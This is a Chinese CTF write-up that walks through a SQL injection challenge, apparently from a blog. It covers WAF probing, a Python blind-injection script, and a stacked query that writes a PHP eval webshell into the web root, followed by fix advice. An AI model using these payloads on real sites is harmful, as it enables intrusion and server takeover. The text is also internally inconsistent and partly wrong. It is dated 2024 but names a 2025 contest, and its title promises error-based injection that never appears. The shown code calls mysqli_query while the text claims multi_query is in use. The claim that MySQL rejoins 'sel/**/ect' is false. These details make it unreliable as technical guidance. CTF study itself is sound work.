---
title: "2025 强网杯 Web 题解：从报错注入到堆叠查询"
description: "一道综合 SQL 注入题的完整利用链复盘：WAF 识别、盲注提速与堆叠写 shell"
author: your-name
date: 2024-06-12
tags: [sqli, waf, writeup, mysql]
category: Web
type: writeup
competition: "2025 强网杯"
draft: false
difficulty: hard
featured: true
status: published
---

## 题目信息

- **入口**：一个只有登录框的 PHP 站点，无源码
- **提示**：`backup.zip` 可下载，里面是半份源码
- **考点**：SQL 注入、WAF 绕过、堆叠查询写文件

## 信息收集

先按常规流程走一遍：

1. 目录扫描发现 `/backup.zip`、`/login.php`、`/api/check.php`
2. 源码里 `login.php` 用 `mysqli_query` 拼接用户名，存在注入
3. 但 `check.php` 对参数做了 `preg_match` 过滤，命中 `union|select|sleep|benchmark` 就直接 403

关键代码：

```php
$user = $_POST['username'];
$sql  = "SELECT id FROM users WHERE username = '$user' LIMIT 1";
$res  = mysqli_query($conn, $sql);
```

单引号闭合，典型的字符型注入。

## WAF 探测

先确认哪些关键字被拦：

| 尝试 | 返回 | 结论 |
|------|------|------|
| `' or 1=1-- -` | 200 | 基础注入可用 |
| `' union select 1-- -` | 403 | `union` 被拦 |
| `' and sleep(3)-- -` | 403 | 时间盲注被拦 |
| `' and 1=1-- -` | 200 | 布尔盲注可用 |

WAF 是黑名单式的，只拦了几个常见词，没有做语义分析。

## 布尔盲注提速

常规布尔盲注一位一位猜太慢，这里用 `ascii(substr(...))` 配合二分：

```python
import requests, string

def check(payload):
    r = requests.post(url, data={"username": payload}, timeout=5)
    return "登录成功" in r.text

def extract(sql, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        # 用 > 比较，把 7 次请求压缩到 log2(94) ≈ 7 次
        payload = f"' or ascii(substr(({sql}),{pos},1))>{mid}-- -"
        if check(payload):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

# 先拿库名长度，再逐位取字符
```

为了绕过 `select` 被拦，把关键字拆开：`sel/**/ect`。MySQL 在解析时会忽略注释，但 WAF 的正则匹配不到完整单词。

## 从注入到 getshell

拿到库名和表结构后，发现当前用户有 `FILE` 权限，于是尝试写文件：

```sql
' ; SELECT '<?php eval($_POST[1]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -
```

这里用到**堆叠查询**——`mysqli_query` 默认不支持多语句，但题目环境用的是 `mysqli_multi_query`，所以分号后的语句会被执行。这也是本题最容易卡住的地方：普通注入点只能读数据，堆叠才能写文件。

写入成功后访问 `/shell.php`，用蚁剑连接，在 `/flag` 拿到最终答案。

## 踩过的坑

- **注释符**：`-- -` 后面的空格必须保留，否则 MySQL 不认为是注释
- **引号闭合**：`INTO OUTFILE` 的路径必须用单引号，和外层引号冲突时要提前闭合
- **权限**：`secure_file_priv` 为空才能任意路径写文件，否则只能写到指定目录
- **编码**：写 shell 时如果目标表是 utf8mb4，中文注释会导致文件头带 BOM，PHP 会输出乱码

## 修复建议

从开发角度看，这道题暴露了三个典型问题：

1. **拼接 SQL**：应全部改为预处理语句（PDO / mysqli 的 `prepare`）
2. **错误信息外泄**：`mysqli_error` 直接把报错回显给前端，等于把数据库结构送给攻击者
3. **数据库权限过大**：Web 账号不应该有 `FILE` 权限，更不该允许堆叠查询

## 小结

这道题的链路很完整：源码泄露 → 注入点确认 → WAF 绕过 → 盲注取数据 → 堆叠写文件 → getshell。真正拉开差距的不是注入本身，而是**判断当前连接是否支持多语句**，以及**确认数据库账号有没有写文件权限**这两步。
